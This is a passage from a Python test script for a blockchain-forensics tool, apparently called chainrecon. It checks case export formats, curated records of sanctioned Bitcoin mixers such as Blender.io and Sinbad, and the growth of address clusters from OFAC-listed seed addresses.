        check("a 401-node graph is listed with the note; the 7-node graph is drawn",
              any("graph too large to draw in the PDF (401 nodes); see the HTML" in t for t in LOG150)
              and DRAWN150 == [7], str(DRAWN150))
        check("no markup reaches the PDF: a label \"Ex <b>\" is written literally, never as markdown",
              any("Ex <b>" in t for t in LOG150) and not any(t.endswith("[markdown]") for t in LOG150))
    else:
        check("PDF tests need fpdf2 (not installed): skipped", True)
    pdf150.document, pdf150.available = saved150[1], (lambda: False)
    def nofpdf(title):
        raise pdf150.PdfError(pdf150.INSTALL_HINT)
    pdf150.document = nofpdf
    r150n = CliRunner().invoke(cli110.app, ["case", "export", "big", "--out", str(tmp150 / "nopdf")])
    html150 = (tmp150 / "nopdf" / "big-case.html").read_text(encoding="utf-8")
    check("without the pdf extra: no PDF, and the terminal and the HTML say so",
          r150n.exit_code == 0 and not (tmp150 / "nopdf" / "big-case.pdf").exists()
          and "no PDF: install the pdf extra" in r150n.output and "no PDF: install the pdf extra" in html150,
          r150n.output[-300:])
finally:
    case110.CASES_DIR, pdf150.document, pdf150.available, cf149._pdf_graph = saved150

section("151. case export --format graphml|gexf|csv: one step graph through the exporters (add-graph-groups 4.3)")
tmp151 = Path110(tempfile110.mkdtemp(prefix="cr151-"))
saved151 = case110.CASES_DIR
try:
    case110.CASES_DIR = tmp151 / "cases"
    case110.new("theft")
    (tmp151 / "g.json").write_text(json100.dumps(inv148), encoding="utf-8")
    case110.add_graph("theft", str(tmp151 / "g.json"))
    case110.add_graph("theft", str(tmp151 / "g.json"))
    outs151 = {}
    for fmt in ("graphml", "gexf", "csv"):
        r = CliRunner().invoke(cli110.app, ["case", "export", "theft", "--graph", "1", "--format", fmt,
                                            "--out", str(tmp151 / "out")])
        p = tmp151 / "out" / f"theft-graph1.{fmt}"
        outs151[fmt] = p.read_text(encoding="utf-8") if p.exists() else ""
        check(f"--format {fmt} writes theft-graph1.{fmt}", r.exit_code == 0 and outs151[fmt], r.output[-200:])
    check("GraphML: one node per drawn address and the summary, with entity and risk attributes",
          outs151["graphml"].count("<node ") == 7 and '<data key="n_kind">summary</data>' in outs151["graphml"]
          and 'attr.name="entity_id"' in outs151["graphml"] and '<data key="n_risk">0</data>' in outs151["graphml"])
    rows151 = list(csv147.reader(io147.StringIO(outs151["csv"])))
    check("CSV: the same header as trace --export, one row per arrow",
          rows151[0] == export147.CSV_HEAD and len(rows151) == 7, str(len(rows151)))
    r151 = CliRunner().invoke(cli110.app, ["case", "export", "theft", "--graph", "1", "--graph", "2", "--format", "csv",
                                           "--out", str(tmp151 / "two")])
    check("two graphs with a link-analysis format are refused and nothing is written",
          r151.exit_code == 1 and "--format csv takes exactly one --graph" in r151.output and not (tmp151 / "two").exists())
    r151 = CliRunner().invoke(cli110.app, ["case", "export", "theft", "--format", "pdf"])
    check("an unknown format is refused", r151.exit_code == 1 and "--format must be" in r151.output)
finally:
    case110.CASES_DIR = saved151

section("152. Custodial mixer records: sources, same_as an OFAC holder, no document seeds (add-custodial-mixers 1.2)")
import pathlib as pathlib152
from chainrecon.labels import bulk as bulk152, audit as audit152
cur152 = labels.curated_entities()
MIX152 = ("cr:blender", "cr:sinbad", "cr:chipmixer", "cr:bitcoin-fog")
check("Blender.io, Sinbad, ChipMixer and Bitcoin Fog are curated mixing services with a mixer block",
      all(i in cur152 and cur152[i]["categories"] == ["mixing_service"] and cur152[i]["mixer"]
          and cur152[i]["mixer"]["custodial"] is True and cur152[i]["mixer"]["chains"] == ["btc"]
          for i in MIX152))
check("each says when and how it ended, with an http(s) source, and lists the documents checked",
      all(re149.match(r"\d{4}-\d{2}-\d{2}$", cur152[i]["mixer"]["ended"]) and cur152[i]["mixer"]["ended_how"]
          and cur152[i]["mixer"]["ended_source"].startswith("https://") and cur152[i]["mixer"]["checked"]
          for i in MIX152))
check("each carries risk mixer with a source",
      all(cur152[i]["risk"] == "mixer" and "https://" in cur152[i]["risk_source"] for i in MIX152))
check("Blender.io and Sinbad are same_as their OpenSanctions holders, all four their GraphSense actors; none another mixer",
      cur152["cr:blender"]["same_as"] == ["os:NK-KufmBdWzVt6DBj8Ertkgoh", "blenderio"]
      and cur152["cr:sinbad"]["same_as"] == ["os:NK-3vNcvaCkqnTczbAYtrBVqj", "sinbadio"]
      and cur152["cr:chipmixer"]["same_as"] == ["chipmixer"] and cur152["cr:bitcoin-fog"]["same_as"] == ["bitcoinfog"])
check("no known.json entry is a document seed: no court document read prints a mixer's own address",
      not any(isinstance(v, dict) and v.get("entity") in MIX152 for v in json.loads((pathlib152.Path(labels.__file__).parent / "known.json").read_text(encoding="utf-8")).values()))
check("other curated records have no mixer block", cur152["cr:mexc"]["mixer"] is None)
dir152 = pathlib152.Path(tempfile.mkdtemp())
real152 = (bulk152.DB_PATH, bulk152.HIDDEN_PATH)
bulk152.DB_PATH, bulk152.HIDDEN_PATH = dir152 / "bulk_labels.sqlite", dir152 / "hidden_labels.json"
bulk152._reset()
labels._KNOWN.clear()
BL152 = "1BoatSLRHtKNngkdXEeobR76b53LETtpyT"
try:
    bulk152.replace_dataset({"dataset": "os-us_ofac_sdn", "title": "OFAC SDN", "source": "OFAC",
                             "source_kind": "official-list", "url": "", "licence": "", "imported_at": "2026-11-25"},
                            [{"key": BL152, "chain": "btc", "name": "OFAC SDN (sanctioned)", "type": "sanctioned",
                              "category": "sanctioned", "upstream": "", "licence": "", "imported_at": "2026-11-25",
                              "lastmod": "", "confidence": "", "strength": 3, "kind": "attribution",
                              "actor": "os:NK-KufmBdWzVt6DBj8Ertkgoh",
                              "sanction": '{"list": "OFAC SDN", "program": "CYBER2"}'}])
    h152 = labels.lookup(BL152)
    check("an OFAC row of Blender.io's holder: entity cr:blender named Blender.io, type stays sanctioned",
          h152 and h152["type"] == "sanctioned" and h152["entity"]["id"] == "cr:blender"
          and h152["entity"]["name"] == "Blender.io", str(h152 and h152.get("entity")))
    a152 = audit152.audit()
    check("labels audit lists the four mixers as flagged with a source, none unsourced",
          all(any(f["id"] == i for f in a152["risk_flagged"]) for i in MIX152)
          and not any(f["id"] in MIX152 for f in a152["risk_unsourced"]))
finally:
    bulk152.DB_PATH, bulk152.HIDDEN_PATH = real152
    bulk152._reset()
    labels._KNOWN.clear()

section("153. A curated custodial mixer gives mixer beside sanctions; the type and score stay (add-custodial-mixers 1.3)")
import pathlib as pathlib153
from chainrecon.labels import bulk as bulk153, audit as audit153
dir153 = pathlib153.Path(tempfile.mkdtemp())
real153 = (bulk153.DB_PATH, bulk153.HIDDEN_PATH)
bulk153.DB_PATH, bulk153.HIDDEN_PATH = dir153 / "bulk_labels.sqlite", dir153 / "hidden_labels.json"
bulk153._reset()
labels._KNOWN.clear()
BL153, NS153, SB153 = "1BoatSLRHtKNngkdXEeobR76b53LETtpyT", "1dice8EMZmqKvrGE4Qc9bUFf9PX3xaYDp", "3J98t1WpEZ73CNmQviecrnyiWrnqRhWNLy"


def row153(key, actor):
    return {"key": key, "chain": "btc", "name": "OFAC SDN (sanctioned)", "type": "sanctioned",
            "category": "sanctioned", "upstream": "", "licence": "", "imported_at": "2026-11-25", "lastmod": "",
            "confidence": "", "strength": 3, "kind": "attribution", "actor": actor,
            "sanction": '{"list": "OFAC SDN", "program": "CYBER2"}'}


try:
    bulk153.replace_dataset({"dataset": "os-us_ofac_sdn", "title": "OFAC SDN", "source": "OFAC",
                             "source_kind": "official-list", "url": "", "licence": "", "imported_at": "2026-11-25"},
                            [row153(BL153, "os:NK-KufmBdWzVt6DBj8Ertkgoh"), row153(NS153, "os:NK-nosource"),
                             row153(SB153, "os:NK-3vNcvaCkqnTczbAYtrBVqj")])
    labels._ENTITIES["cr:nosource153"] = dict(labels.curated_entities()["cr:blender"], id="cr:nosource153",
                                              name="No Source Mixer", same_as=["os:NK-nosource"], risk_source="")
    c153 = labels.risk_categories(BL153)
    check("an OFAC Blender.io address: sanctions (100) and mixer (90) with basis naming cr:blender",
          [(e["category"], e["weight"]) for e in c153] == [("sanctions", 100), ("mixer", 90)]
          and c153[1]["basis"].startswith("cr:blender — OFAC designation of 2022-05-06"), str(c153))
    check("given the looked-up label (as the label command does), the categories keep mixer",
          [e["category"] for e in labels.risk_categories(BL153, labels.lookup(BL153))] == ["sanctions", "mixer"])
    check("its score is 100 and its type stays sanctioned",
          labels.risk_score(BL153) == 100 and labels.type_of(BL153) == "sanctioned")
    check("Sinbad's OFAC address gets mixer too",
          [e["category"] for e in labels.risk_categories(SB153)] == ["sanctions", "mixer"])
    check("a mixer flag without a source gives no category; sanctions stays",
          [e["category"] for e in labels.risk_categories(NS153)] == ["sanctions"])
    check("labels audit lists the unsourced mixer flag",
          any(f["id"] == "cr:nosource153" for f in audit153.audit()["risk_unsourced"]))
finally:
    labels._ENTITIES.pop("cr:nosource153", None)
    bulk153.DB_PATH, bulk153.HIDDEN_PATH = real153
    bulk153._reset()
    labels._KNOWN.clear()

section("154. Mixer catalogue and seeds: holders on official lists, spelling kept, hints (add-custodial-mixers 1.4)")
import pathlib as pathlib154
from chainrecon import mixers as mixers154
from chainrecon.labels import bulk as bulk154
dir154 = pathlib154.Path(tempfile.mkdtemp())
real154 = (bulk154.DB_PATH, bulk154.HIDDEN_PATH)
bulk154.DB_PATH, bulk154.HIDDEN_PATH = dir154 / "bulk_labels.sqlite", dir154 / "hidden_labels.json"
bulk154._reset()
labels._KNOWN.clear()
A154, B154, C154, D154 = ("1BoatSLRHtKNngkdXEeobR76b53LETtpyT", "1dice8EMZmqKvrGE4Qc9bUFf9PX3xaYDp",
                          "3J98t1WpEZ73CNmQviecrnyiWrnqRhWNLy", "1HLoD9E4SDFFPDiYfNYnkBLQ85Y51J3Zb1")


def row154(key, actor=""):
    return {"key": key, "chain": "btc", "name": "OFAC SDN (sanctioned)", "type": "sanctioned",
            "category": "sanctioned", "upstream": "", "licence": "", "imported_at": "2026-11-25", "lastmod": "",
            "confidence": "", "strength": 3, "kind": "attribution", "actor": actor,
            "sanction": '{"list": "OFAC SDN", "program": "CYBER2"}'}


def meta154(name):
    return {"dataset": name, "title": name, "source": name, "source_kind": "official-list", "url": "",
            "licence": "", "imported_at": "2026-11-25"}


try:
    check("the catalogue is the four curated mixers in file order",
          [r["name"] for r in mixers154.catalogue()] == ["Blender.io", "Sinbad", "ChipMixer", "Bitcoin Fog"])
    check("a mixer is found by id, name or website in any spelling",
          all(mixers154.find(n)["id"] == i for n, i in (("blender", "cr:blender"), ("Blender.io", "cr:blender"),
                                                        ("cr:sinbad", "cr:sinbad"), ("SINBAD.IO", "cr:sinbad"),
                                                        ("bitcoin fog", "cr:bitcoin-fog"),
                                                        ("Bitcoin-Fog", "cr:bitcoin-fog"),
                                                        ("ChipMixer", "cr:chipmixer"))))
    try:
        mixers154.find("helix")
        err154 = ""
    except LookupError as e:
        err154 = str(e)
    check("an unknown mixer is an error naming the catalogue",
          "Blender.io, Sinbad, ChipMixer, Bitcoin Fog" in err154, err154)
    s154 = mixers154.seeds(mixers154.find("blender"))
    check("no sanctions import: no list seeds, the hint to run update-labels --opensanctions",
          s154["seeds"] == [] and mixers154.NO_LIST_HINT in s154["notes"], str(s154["notes"]))
    bulk154.replace_dataset(meta154("os-us_ofac_sdn"),
                            [row154(A154, "os:NK-KufmBdWzVt6DBj8Ertkgoh"), row154(B154, "os:NK-KufmBdWzVt6DBj8Ertkgoh"),
                             row154(C154, "os:NK-3vNcvaCkqnTczbAYtrBVqj"), row154(D154.lower(), "os:NK-KufmBdWzVt6DBj8Ertkgoh")])
    bulk154.replace_dataset(meta154("ofac-0xb10c"), [row154(A154), row154("1" + "Q" * 33)])
    s154 = mixers154.seeds(mixers154.find("blender"))
    by154 = {x["key"]: x for x in s154["seeds"]}
    check("Blender.io's seeds are its holder's rows; a 0xB10C row without a holder adds none",
          sorted(by154) == sorted(k.lower() for k in (A154, B154, D154)), str(sorted(by154)))
    check("a seed keeps the source's spelling and names its lists and programme",
          by154[A154.lower()]["address"] == A154 and by154[A154.lower()]["kind"] == "list"
          and by154[A154.lower()]["basis"].startswith("OFAC SDN · CYBER2, downloaded 2026-11-25")
          and not by154[A154.lower()]["spelling_lost"])
    check("a row stored without its spelling is marked and the hint says to import again",
          by154[D154.lower()]["spelling_lost"] and mixers154.SPELLING_HINT in s154["notes"])
    check("Sinbad's seeds are its own holder's", [x["address"] for x in mixers154.seeds(mixers154.find("sinbad"))["seeds"]]
          == [C154])
    n154 = mixers154.seeds(mixers154.find("chipmixer"))
    check("ChipMixer has no seeds: 'no published addresses found' with the documents checked",
          n154["seeds"] == [] and n154["notes"][0].startswith("no published addresses found (checked: https://"))
    labels._load()
    labels._KNOWN[D154.lower()] = {"name": "ChipMixer", "type": "mixer", "entity": "cr:chipmixer", "chain": "btc",
                                    "source": "fixture court document, p. 1", "source_kind": "court"}
    labels._KNOWN["1" + "R" * 33] = {"name": "ChipMixer?", "type": "mixer", "entity": "cr:chipmixer", "chain": "btc",
                                      "source": "a blog", "source_kind": "research"}
    d154 = mixers154.seeds(mixers154.find("chipmixer"))["seeds"]
    check("a known.json mixer entry citing a court document is a document seed; a blog is not",
          [(x["kind"], x["basis"]) for x in d154] == [("document", "fixture court document, p. 1")], str(d154))
    sp154 = bulk154._db().execute("SELECT spelled FROM imported WHERE key = ?", (A154.lower(),)).fetchall()
    check("imported rows keep a base58 key's spelling in `spelled`", sp154 and sp154[0][0] == A154, str(sp154))
finally:
    bulk154.DB_PATH, bulk154.HIDDEN_PATH = real154
    bulk154._reset()
    labels._KNOWN.clear()

section("155. Seeded clusters in the store: columns added in place, found by mixer and by member (add-custodial-mixers 2.1)")
import sqlite3 as sqlite155, pathlib as pathlib155, json as json155
real155 = store.DB_PATH
store.DB_PATH = pathlib155.Path(tempfile.mkdtemp(prefix="cr155-")) / "transfers.sqlite"
try:
    c155 = sqlite155.connect(store.DB_PATH)
    c155.executescript("""CREATE TABLE clusters (id INTEGER PRIMARY KEY, chain TEXT NOT NULL, method TEXT NOT NULL,
        seed TEXT NOT NULL, created_at INTEGER, updated_at INTEGER, params TEXT, complete INTEGER, stop_reason TEXT,
        confidence TEXT, confidence_reason TEXT, coinjoins_skipped INTEGER DEFAULT 0, wide_links INTEGER DEFAULT 0);
        INSERT INTO clusters (chain, method, seed, complete) VALUES ('btc', 'common-input', 'OLD155', 1);
        PRAGMA user_version=12;""")
    c155.commit()
    c155.close()
    cols155 = [r[1] for r in store._conn().execute("PRAGMA table_info(clusters)")]
    check("a 4.6-era store gains clusters.seed_entity, seeds and meets, keeps its cluster, version 13 or later",
          cols155[-3:] == ["seed_entity", "seeds", "meets"]
          and store._conn().execute("PRAGMA user_version").fetchone()[0] >= 13
          and store.cluster_load(1)["seed"] == "OLD155" and store.cluster_load(1)["seed_entity"] is None)
    seeds155 = json155.dumps([{"address": "S1", "source": "os-us_ofac_sdn"}, {"address": "S2", "source": "os-us_ofac_sdn"}])
    k155 = store.cluster_create("btc", "common-input", "S1", "{}", 1000, seed_entity="cr:blender", seeds=seeds155)
    store.cluster_write(k155, "btc", "common-input", {}, [{"address": "S1", "distance": 0}, {"address": "S2", "distance": 0},
                                                          {"address": "A155", "distance": 1, "via_tx": "t1"}])
    l155 = store.cluster_load(k155)
    check("a seeded cluster reloads with its mixer and seeds",
          l155["seed_entity"] == "cr:blender" and json155.loads(l155["seeds"])[1]["address"] == "S2"
          and len(l155["members"]) == 3)
    check("found by mixer, chain and method; not for another mixer or chain",
          store.cluster_seeded("btc", "common-input", "cr:blender") == k155
          and store.cluster_seeded("btc", "common-input", "cr:sinbad") is None
          and store.cluster_seeded("ltc", "common-input", "cr:blender") is None)
    check("a member's mixer in one lookup; an ordinary cluster's member has none",
          store.cluster_entity_of("btc", "common-input", "A155") == "cr:blender"
          and store.cluster_entity_of("btc", "common-input", "OLD155") is None
          and store.cluster_entity_of("btc", "common-input", "NOPE") is None)
    check("brief and list carry the mixer", store.cluster_brief(k155)["seed_entity"] == "cr:blender"
          and {x["id"]: x["seed_entity"] for x in store.cluster_list()}[k155] == "cr:blender")
finally:
    store.DB_PATH = real155

section("156. A mixer's cluster grown from all its seeds: caps, stop text, incremental, offline (add-custodial-mixers 2.2)")
import pathlib as pathlib156
from chainrecon import mixers as mixers156, cluster as cl156
from chainrecon.labels import bulk as bulk156
dir156 = pathlib156.Path(tempfile.mkdtemp())
real156 = (bulk156.DB_PATH, bulk156.HIDDEN_PATH)
saved156 = (bitcoin.co_inputs, chains.OFFLINE, chains.FORCE_FRESH)
bulk156.DB_PATH, bulk156.HIDDEN_PATH = dir156 / "bulk_labels.sqlite", dir156 / "hidden_labels.json"
bulk156._reset()
G156, READS156 = {}, []
BLH156, SBH156 = "os:NK-KufmBdWzVt6DBj8Ertkgoh", "os:NK-3vNcvaCkqnTczbAYtrBVqj"


def seed156(n):
    return f"bc1qblender{n:03d}"


def co156(address, chain="btc", max_txs=None):
    READS156.append(address)
    if callable(G156.get("*")):
        return G156["*"](address)
    return {"links": G156.get(address, []), "txs": 10, "cut": address in G156.get("_cut", ())}


def ofac156(rows):
    bulk156.replace_dataset({"dataset": "os-us_ofac_sdn", "title": "OFAC SDN", "source": "OFAC",
                             "source_kind": "official-list", "url": "", "licence": "", "imported_at": "2026-11-25"},
                            [{"key": k, "chain": "btc", "name": "OFAC SDN (sanctioned)", "type": "sanctioned",
                              "category": "sanctioned", "upstream": "", "licence": "", "imported_at": "2026-11-25",
                              "lastmod": "", "confidence": "", "strength": 3, "kind": "attribution", "actor": a,
                              "sanction": '{"list": "OFAC SDN", "program": "CYBER2"}'} for k, a in rows])


BL156 = mixers156.find("blender")
bitcoin.co_inputs = co156
chains.OFFLINE, chains.FORCE_FRESH = False, False
try:
    store.clear()
    labels._KNOWN.clear()
    labels._load()
    ofac156([(seed156(1), BLH156), (seed156(2), BLH156)])
    G156.update({seed156(1): [{"txid": "t1", "inputs": ["bc1qa156"], "wide": False, "coinjoin": None}],
                 "bc1qa156": [{"txid": "t1", "inputs": [seed156(1)], "wide": False, "coinjoin": None},
                              {"txid": "t2", "inputs": ["bc1qbinance156"], "wide": False, "coinjoin": None}]})
    labels._KNOWN["bc1qbinance156"] = {"name": "Binance", "type": "exchange", "source": "fixture"}
    g156 = mixers156.grow(BL156)["clusters"]["btc"]
    d156 = {m["address"]: (m["distance"], m["via_tx"], m["not_expanded"]) for m in g156["members"]}
    check("two seeds at distance 0 and a co-signer at distance 1 via its transaction",
          d156[seed156(1)][:2] == (0, None) and d156[seed156(2)][:2] == (0, None)
          and d156["bc1qa156"][:2] == (1, "t1"), str(d156))
    check("an exchange met is kept, not read, and named",
          d156["bc1qbinance156"][2] == "Binance (exchange)" and "bc1qbinance156" not in READS156
          and "reaches Binance (exchange) — not expanded" in g156["stop_reason"] and not g156["complete"],
          g156["stop_reason"])
    check("heuristic common-input, seeded from Blender.io, confidence reason names the seed source",
          g156["kind"] == "heuristic" and g156["method"] == "common-input"
          and g156["seeded_from"] == {"entity": "cr:blender", "name": "Blender.io", "source": "os-us_ofac_sdn"}
          and g156["confidence_reason"].endswith("; seeds from os-us_ofac_sdn"), str(g156["seeded_from"]))
    check("seeds are read before other members",
          READS156[:2] == [seed156(1), seed156(2)], str(READS156))

    # 45 seeds and an endless supply of co-signers
    store.clear()
    G156.clear()
    READS156.clear()
    ofac156([(seed156(i), BLH156) for i in range(1, 46)])
    CNT156 = {"n": 0}

    def endless156(address):
        CNT156["n"] += 1
        return {"links": [{"txid": f"e{CNT156['n']}", "inputs": [f"bc1qn{CNT156['n']}x"], "wide": False,
                           "coinjoin": None}], "txs": 3, "cut": False}
    G156["*"] = endless156
    g156 = mixers156.grow(BL156)["clusters"]["btc"]
    check("45 seeds, defaults: 25 seeds read, stopped with seeds and members left",
          g156["reads"] == 25 and set(READS156) <= {seed156(i) for i in range(1, 46)}
          and "stopped after 25 histories read — 20 seeds and 25 members not read yet; run again to grow"
          in g156["stop_reason"] and not g156["complete"], g156["stop_reason"])
    first156 = set(READS156)
    READS156.clear()
    g156 = mixers156.grow(BL156)["clusters"]["btc"]
    check("the second run reads the 20 remaining seeds first, none of the first 25",
          len(READS156) == 25 and not (set(READS156) & first156)
          and set(READS156[:20]) == {seed156(i) for i in range(1, 46)} - first156, str(READS156[:3]))

    # a seed gone from the list, a new seed, a cut history
    ofac156([(seed156(i), BLH156) for i in range(2, 47)])
    G156.clear()
    G156["_cut"] = (seed156(46),)
    READS156.clear()
    g156 = mixers156.grow(BL156, max_reads=500)["clusters"]["btc"]
    sd156 = {x["address"]: x for x in g156["seeds"]}
    check("a new seed joins at distance 0 and is read; a seed no longer listed stays a member marked gone",
          seed156(46) in READS156 and {m["address"]: m["distance"] for m in g156["members"]}[seed156(46)] == 0
          and sd156[seed156(1)].get("gone") and seed156(1) in {m["address"] for m in g156["members"]})
    check("a member with a history longer than the depth is cut and the cluster incomplete",
          "history-cut" in g156["stop_codes"] and not g156["complete"], str(g156["stop_codes"]))

    # caps
    READS156.clear()
    try:
        mixers156.grow(BL156, max_addresses=20_000)
        e156 = ""
    except cl156.ClusterError as e:
        e156 = str(e)
    check("--max-addresses above 10,000 is refused before any read", "10,000" in e156 and READS156 == [], e156)
    chains.OFFLINE = True
    g156 = mixers156.grow(BL156)["clusters"]["btc"]
    check("offline: the stored cluster with its date, said offline, no request",
          READS156 == [] and g156["offline"] and "offline — stored cluster only" in g156["stop_reason"]
          and g156["size"] >= 46)
    chains.OFFLINE = False

    # no probable-service stop for a mixer
    store.clear()
    ofac156([(seed156(1), BLH156)])
    G156.clear()
    G156[seed156(1)] = [{"txid": "big", "inputs": [f"bc1qw{i}" for i in range(2_100)], "wide": True,
                         "coinjoin": None}]
    READS156.clear()
    g156 = mixers156.grow(BL156, max_reads=2, max_addresses=3_000)["clusters"]["btc"]
    check("past 2,000 addresses a mixer's cluster keeps growing: the address cap is the bound",
          g156["reads"] == 2 and "probable-service" not in g156["stop_codes"] and g156["size"] == 2_101,
          str((g156["reads"], g156["stop_codes"], g156["size"])))

    # spelling lost and no seeds
    store.clear()
    ofac156([("1boatslrhtknngkdxeeobr76b53lettpyt", BLH156)])
    READS156.clear()
    r156 = mixers156.grow(BL156)
    check("a seed without its spelling is not read; the hint says to import again",
          READS156 == [] and r156["clusters"]["btc"] is None and mixers156.SPELLING_HINT in r156["notes"])
finally:
    bitcoin.co_inputs, chains.OFFLINE, chains.FORCE_FRESH = saved156
    bulk156.DB_PATH, bulk156.HIDDEN_PATH = real156
    bulk156._reset()
    labels._KNOWN.clear()
    store.clear()

section("157. Ordinary clusters stop at a mixer's; a mixer's takes in an ordinary one; two mixers stay apart (add-custodial-mixers 2.3)")
bulk156.DB_PATH, bulk156.HIDDEN_PATH = dir156 / "bulk157.sqlite", dir156 / "hidden157.json"
bulk156._reset()
bitcoin.co_inputs = co156
chains.OFFLINE, chains.FORCE_FRESH = False, False
SB157 = mixers156.find("sinbad")
try:
    store.clear()
    labels._KNOWN.clear()
    labels._load()
    ofac156([(seed156(1), BLH156), ("bc1qsinbad001", SBH156)])
    G156.clear()
    G156.update({seed156(1): [{"txid": "t1", "inputs": ["bc1qm157"], "wide": False, "coinjoin": None}]})
    mixers156.grow(BL156)
    G156.update({"bc1qu157": [{"txid": "u1", "inputs": ["bc1qm157", "bc1qq157"], "wide": False, "coinjoin": None}],
                 "bc1qq157": [{"txid": "u1", "inputs": ["bc1qu157", "bc1qm157"], "wide": False, "coinjoin": None}]})
    READS156.clear()
    u157 = cl156.grow("bc1qu157", "btc")
    mem157 = {m["address"] for m in u157["members"]}
    check("an ordinary cluster does not take in a member of Blender.io's cluster and says where it stopped",
          "bc1qm157" not in mem157 and "bc1qq157" in mem157 and not u157["complete"] and "mixer" in u157["stop_codes"]
          and "reaches Blender.io (mixer; heuristic cluster) — not expanded" in u157["stop_reason"]
          and store.cluster_entity_of("btc", "common-input", "bc1qm157") == "cr:blender", u157["stop_reason"])
    G156["bc1qv157"] = [{"txid": "v1", "inputs": ["bc1qsinbad001"], "wide": False, "coinjoin": None}]
    v157 = cl156.grow("bc1qv157", "btc")
    check("an ordinary cluster stops at a mixer's seed not yet in any cluster",
          [m["address"] for m in v157["members"]] == ["bc1qv157"]
          and "reaches Sinbad (mixer; heuristic cluster) — not expanded" in v157["stop_reason"], v157["stop_reason"])
    try:
        cl156.grow("bc1qm157", "btc")
        e157 = ""
    except cl156.ClusterError as e:
        e157 = str(e)
    check("cluster on a member of a mixer's cluster names the mixer and points to mixers show",
          "Blender.io (mixer; heuristic cluster)" in e157 and "mixers show" in e157, e157)
    G156[seed156(1)] = [{"txid": "t1", "inputs": ["bc1qm157"], "wide": False, "coinjoin": None},
                        {"txid": "t3", "inputs": ["bc1qq157"], "wide": False, "coinjoin": None}]
    g157 = mixers156.grow(BL156, fresh=True)["clusters"]["btc"]
    mem157 = {m["address"] for m in g157["members"]}
    check("Blender.io's cluster takes in the ordinary cluster it reaches and names its seed and size",
          {"bc1qu157", "bc1qq157"} <= mem157 and g157["merged_from"] == [{"seed": "bc1qu157", "size": 2}]
          and store.cluster_entity_of("btc", "common-input", "bc1qu157") == "cr:blender", str(g157["merged_from"]))
    G156["bc1qsinbad001"] = [{"txid": "s1", "inputs": ["bc1qm157"], "wide": False, "coinjoin": None}]
    s157 = mixers156.grow(SB157)["clusters"]["btc"]
    check("two mixers' clusters stay apart; Sinbad's says it reached Blender.io's",
          [m["address"] for m in s157["members"]] == ["bc1qsinbad001"]
          and "reaches Blender.io (mixer cluster) — not merged" in s157["stop_reason"]
          and store.cluster_entity_of("btc", "common-input", "bc1qm157") == "cr:blender", s157["stop_reason"])
finally:
    bitcoin.co_inputs, chains.OFFLINE, chains.FORCE_FRESH = saved156
    bulk156.DB_PATH, bulk156.HIDDEN_PATH = real156
    bulk156._reset()
    labels._KNOWN.clear()
    store.clear()

section("158. Members of a mixer's cluster are mixer-cluster leads in label, API, trace and graph facts; never labels (add-custodial-mixers 3.1)")
import json as json158
from chainrecon import mixers as mixers158, trace as trace158, graphfacts as graphfacts158, webapp as webapp158
bulk156.DB_PATH, bulk156.HIDDEN_PATH = dir156 / "bulk158.sqlite", dir156 / "hidden158.json"
bulk156._reset()
saved158 = (trace158._outflows, trace158.offramp.detect, trace158.deadend.of, trace158.coinjoin_steps,
            trace158.history_cut, trace158.labels.enrich, trace158.prices.native_price, chains.OFFLINE)
OUT158 = []
try:
    store.clear()
    labels._KNOWN.clear()
    labels._load()
    ofac156([(seed156(1), BLH156)])
    k158 = store.cluster_create("btc", "common-input", seed156(1), "{}", 1000, seed_entity="cr:blender",
                                seeds=json158.dumps([{"address": seed156(1), "source": "os-us_ofac_sdn"}]))
    store.cluster_write(k158, "btc", "common-input", {"confidence": "medium", "complete": 0},
                        [{"address": seed156(1), "distance": 0}, {"address": "bc1qhop1", "distance": 1, "via_tx": "t8"},
                         {"address": "bc1qmember158", "distance": 2, "via_tx": "t9"}])
    ld158 = mixers158.lead("bc1qmember158")
    check("an unlabelled member: a mixer-cluster lead naming Blender.io, its distance, transaction and source",
          ld158 and ld158["kind"] == "heuristic" and ld158["method"] == "mixer-cluster" and ld158["name"] == "Blender.io"
          and ld158["distance"] == 2 and ld158["via_tx"] == "t9" and ld158["seed_source"] == "os-us_ofac_sdn",
          str(ld158))
    check("the lead's line says probably, the method, the hops and an OFAC-listed address",
          mixers158.lead_line(ld158) == "probably a Blender.io wallet (heuristic: mixer-cluster, medium, 2 hops "
                                       "from an OFAC-listed address via t9)", mixers158.lead_line(ld158))
    check("the member keeps type unknown, no label, no risk category, risk 0",
          labels.lookup("bc1qmember158") is None and labels.type_of("bc1qmember158") == "unknown"
          and labels.risk_categories("bc1qmember158") == [] and labels.risk_score("bc1qmember158") == 0)
    check("a seed gets no lead: its own label speaks", mixers158.lead(seed156(1)) is None)
    check("an address in no cluster gets none", mixers158.lead("bc1qnobody158") is None)
    j158 = webapp158.create_app().test_client().get("/api/label?address=bc1qmember158").get_json()
    check("/api/label: label and risk_categories of the address alone, the lead under heuristics",
          j158["label"] is None and j158["risk_categories"] == [] and j158["risk"] == 0
          and len(j158["heuristics"]) == 1 and j158["heuristics"][0]["method"] == "mixer-cluster"
          and j158["heuristics"][0]["name"] == "Blender.io", str(j158.get("heuristics")))
    r158 = CliRunner().invoke(cli110.app, ["label", "bc1qmember158"])
    check("label prints the lead as a lead, not a label",
          "Unknown address" in r158.output and "probably a Blender.io wallet (heuristic: mixer-cluster" in r158.output
          and "a lead, not a label" in r158.output, r158.output)

    # a trace through the member goes on past it
    def outs158(address, chain, top, asset, direction="out", rest=False):
        OUT158.append(address)
        return {"bc1qroot158": [("bc1qmember158", 1.5, 2)], "bc1qmember158": [("bc1qnext158", 1.4, 1)]}.get(address, [])
    trace158._outflows = outs158
    trace158.offramp.detect = lambda *a, **k: None
    trace158.deadend.of = lambda *a, **k: None
    trace158.coinjoin_steps = lambda *a, **k: []
    trace158.history_cut = lambda *a, **k: None
    trace158.labels.enrich = lambda *a, **k: None
    trace158.prices.native_price = lambda *a, **k: None
    tree158, f158 = trace158.build("bc1qroot158", "btc", 3, 3)
    mf158 = [f for f in f158 if f.get("method") == "mixer-cluster"]
    check("the trace has the finding 'funds reach a probable Blender.io wallet (heuristic)' with the amount",
          len(mf158) == 1 and mf158[0]["label"] == "funds reach a probable Blender.io wallet (heuristic)"
          and mf158[0]["kind"] == "heuristic" and mf158[0]["risk"] == 0 and mf158[0]["value_reached"] == 1.5
          and mf158[0]["address"] == "bc1qmember158", str(f158))
    check("the trace continues past the member as before", OUT158[:3] == ["bc1qroot158", "bc1qmember158", "bc1qnext158"],
          str(OUT158))
    fa158 = graphfacts158.facts("btc", ["bc1qmember158", "bc1qnobody158"])
    check("graph facts carry seeded_from for the member, nothing for others",
